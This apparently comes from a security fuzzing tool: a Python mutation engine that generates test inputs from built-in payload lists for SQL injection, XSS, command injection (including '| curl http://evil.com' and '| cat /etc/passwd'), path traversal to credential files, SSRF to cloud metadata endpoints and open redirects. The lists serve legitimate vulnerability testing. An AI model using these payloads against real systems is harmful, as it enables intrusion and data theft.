"""Mutation strategies for adaptive input generation.

Implements semantically guided mutations that leverage CPG structural
information (Challenge 1) rather than purely random byte-level mutation.
"""

from __future__ import annotations

import random
import string
from dataclasses import dataclass, field
from enum import StrEnum
from typing import Any

from secloop.core.models import VulnerabilityClass


class MutationKind(StrEnum):
    BIT_FLIP = "bit_flip"
    BYTE_REPLACE = "byte_replace"
    INSERT = "insert"
    DELETE = "delete"
    HAVOC = "havoc"
    DICTIONARY = "dictionary"
    BOUNDARY = "boundary"
    TAINT_GUIDED = "taint_guided"
    STRUCTURAL = "structural"


@dataclass
class MutationResult:
    input_data: str
    strategy: MutationKind
    metadata: dict[str, Any] = field(default_factory=dict)


# Security-specific payload dictionaries
INJECTION_PAYLOADS: dict[VulnerabilityClass, list[str]] = {
    VulnerabilityClass.SQL_INJECTION: [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "' UNION SELECT null,null,null --",
        "1' AND 1=1 --",
        "admin'--",
        "') OR ('1'='1",
        "' OR 1=1#",
        "1; EXEC xp_cmdshell('whoami')",
        "' WAITFOR DELAY '0:0:5'--",
        "1' ORDER BY 1--",
    ],
    VulnerabilityClass.XSS: [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg/onload=alert(1)>",
        "'\"><script>alert(1)</script>",
        "<body onload=alert(1)>",
        "{{7*7}}",
        "${7*7}",
        "<iframe src=javascript:alert(1)>",
    ],
    VulnerabilityClass.COMMAND_INJECTION: [
        "; ls -la",
        "| cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "& ping -c 3 127.0.0.1",
        "\nid\n",
        ";sleep 5",
        "| curl http://evil.com",
    ],
    VulnerabilityClass.PATH_TRAVERSAL: [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "/etc/shadow",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc/passwd",
    ],
    VulnerabilityClass.SSRF: [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:22",
        "http://localhost:6379/",
        "http://[::1]:80/",
        "http://0.0.0.0:80/",
        "file:///etc/passwd",
        "gopher://127.0.0.1:25/",
    ],
    VulnerabilityClass.OPEN_REDIRECT: [
        "//evil.com",
        "https://evil.com",
        "/\\evil.com",
        "///evil.com",
        "javascript:alert(1)",
    ],
    VulnerabilityClass.DESERIALIZATION: [
        'O:8:"stdClass":0:{}',
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==",
    ],
}

BOUNDARY_VALUES: list[str] = [
    "",
    " ",
    "\x00",
    "\n",
    "\r\n",
    "A" * 1000,
    "A" * 10000,
    "-1",
    "0",
    "1",
    "2147483647",
    "-2147483648",
    "9999999999999999",
    "NaN",
    "Infinity",
    "null",
    "undefined",
    "true",
    "false",
    "[]",
    "{}",
    '{"__proto__":{"isAdmin":true}}',
]


class MutationEngine:
    """Generates mutated inputs using structurally-guided strategies."""

    def __init__(self, seed: int | None = None) -> None:
        self._rng = random.Random(seed)

    def mutate(
        self,
        input_data: str,
        strategy: MutationKind = MutationKind.HAVOC,
        vuln_class: VulnerabilityClass | None = None,
    ) -> MutationResult:
        """Apply a mutation strategy to generate a new test input."""
        dispatch = {
            MutationKind.BIT_FLIP: self._bit_flip,
            MutationKind.BYTE_REPLACE: self._byte_replace,
            MutationKind.INSERT: self._insert,
            MutationKind.DELETE: self._delete,
            MutationKind.HAVOC: self._havoc,
            MutationKind.DICTIONARY: self._dictionary,
            MutationKind.BOUNDARY: self._boundary,
            MutationKind.TAINT_GUIDED: self._taint_guided,
            MutationKind.STRUCTURAL: self._structural,
        }
        mutator = dispatch.get(strategy, self._havoc)
        result = mutator(input_data, vuln_class)
        return MutationResult(input_data=result, strategy=strategy)

    def generate_security_inputs(
        self, vuln_class: VulnerabilityClass, base_input: str = "", count: int = 10
    ) -> list[MutationResult]:
        """Generate targeted security test inputs for a vulnerability class."""
        results: list[MutationResult] = []
        payloads = INJECTION_PAYLOADS.get(vuln_class, [])

        for payload in payloads[:count]:
            if base_input:
                mutated = base_input.replace(self._find_injectable_position(base_input), payload)
            else:
                mutated = payload
            results.append(
                MutationResult(
                    input_data=mutated,
                    strategy=MutationKind.DICTIONARY,
                    metadata={"vuln_class": vuln_class.value, "payload": payload},
                )
            )

        while len(results) < count:
            if payloads:
                payload = self._rng.choice(payloads)
                mutated = self._combine(base_input, payload)
            else:
                mutated = self._havoc(base_input, vuln_class)
            results.append(
                MutationResult(
                    input_data=mutated,
                    strategy=MutationKind.TAINT_GUIDED,
                    metadata={"vuln_class": vuln_class.value},
                )
            )

        return results

    def _bit_flip(self, data: str, _: VulnerabilityClass | None = None) -> str:
        if not data:
            return data
        pos = self._rng.randint(0, len(data) - 1)
        byte_val = ord(data[pos])
        bit = self._rng.randint(0, 7)
        new_val = byte_val ^ (1 << bit)
        return data[:pos] + chr(new_val % 0x10FFFF) + data[pos + 1 :]

    def _byte_replace(self, data: str, _: VulnerabilityClass | None = None) -> str:
        if not data:
            return self._rng.choice(string.printable)
        pos = self._rng.randint(0, len(data) - 1)
        return data[:pos] + self._rng.choice(string.printable) + data[pos + 1 :]

    def _insert(self, data: str, _: VulnerabilityClass | None = None) -> str:
        pos = self._rng.randint(0, len(data))
        insert_len = self._rng.randint(1, 10)
        insertion = "".join(self._rng.choices(string.printable, k=insert_len))
        return data[:pos] + insertion + data[pos:]

    def _delete(self, data: str, _: VulnerabilityClass | None = None) -> str:
        if len(data) <= 1:
            return ""
        pos = self._rng.randint(0, len(data) - 1)
        length = self._rng.randint(1, min(10, len(data) - pos))
        return data[:pos] + data[pos + length :]

    def _havoc(self, data: str, vuln_class: VulnerabilityClass | None = None) -> str:
        ops = [self._bit_flip, self._byte_replace, self._insert, self._delete]
        rounds = self._rng.randint(1, 5)
        result = data
        for _ in range(rounds):
            result = self._rng.choice(ops)(result, vuln_class)
        return result

    def _dictionary(self, data: str, vuln_class: VulnerabilityClass | None = None) -> str:
        if vuln_class and vuln_class in INJECTION_PAYLOADS:
            payload = self._rng.choice(INJECTION_PAYLOADS[vuln_class])
            return self._combine(data, payload)
        return self._havoc(data, vuln_class)

    def _boundary(self, data: str, _: VulnerabilityClass | None = None) -> str:
        return self._rng.choice(BOUNDARY_VALUES)

    def _taint_guided(self, data: str, vuln_class: VulnerabilityClass | None = None) -> str:
        if vuln_class and vuln_class in INJECTION_PAYLOADS:
            payload = self._rng.choice(INJECTION_PAYLOADS[vuln_class])
            return self._combine(data, payload)
        return self._havoc(data, vuln_class)

    def _structural(self, data: str, vuln_class: VulnerabilityClass | None = None) -> str:
        return self._taint_guided(data, vuln_class)

    def _combine(self, base: str, payload: str) -> str:
        if not base:
            return payload
        pos = self._find_injectable_position(base)
        return base.replace(pos, payload, 1) if pos else base + payload

    def _find_injectable_position(self, data: str) -> str:
        for sep in ['"', "'", "=", "&", "?", " "]:
            idx = data.find(sep)
            if idx >= 0 and idx + 1 < len(data):
                end = data.find(sep, idx + 1) if sep in ('"', "'") else len(data)
                candidate = data[idx + 1 : end]
                if candidate:
                    return candidate
        return data
